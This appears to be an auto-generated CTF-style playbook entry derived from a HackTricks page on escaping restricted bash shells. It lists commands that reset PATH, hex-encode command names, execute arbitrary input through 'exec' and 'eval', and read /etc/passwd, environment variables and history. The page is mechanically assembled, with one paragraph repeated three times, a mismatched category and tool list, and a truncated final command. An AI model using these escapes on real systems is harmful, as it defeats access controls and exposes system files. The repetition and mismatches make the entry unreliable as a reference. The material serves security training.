# Bypass Linux Restrictions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45F0FAD6D4A4F0D8`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/bypass-bash-restrictions/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/bypass-bash-restrictions/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

In case you cannot execute external functions and only have access to a limited set of builtins to obtain RCE, there are some handy tricks to do it. Usually you won't be able to use all of the builtins, so you should know all your options to try to bypass the jail. Idea from devploit.\ First of all check all the shell builtins. Then here you have some recommendations:

## Concept

In case you cannot execute external functions and only have access to a limited set of builtins to obtain RCE, there are some handy tricks to do it. Usually you won't be able to use all of the builtins, so you should know all your options to try to bypass the jail. Idea from devploit.\ First of all check all the shell builtins. Then here you have some recommendations:

## Objective

Reproduce the documented solution for Bypass Linux Restrictions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Builtins

## Tools

nmap, curl, wget, netcat, python, strings, file

## Phases

### analysis: Builtins

In case you cannot execute external functions and only have access to a limited set of builtins to obtain RCE, there are some handy tricks to do it. Usually you won't be able to use all of the builtins, so you should know all your options to try to bypass the jail. Idea from devploit.\ First of all check all the shell builtins. Then here you have some recommendations:

**Expected:** # Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: <REDACTED_FLAG>

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/bypass-bash-restrictions/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/bypass-bash-restrictions/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
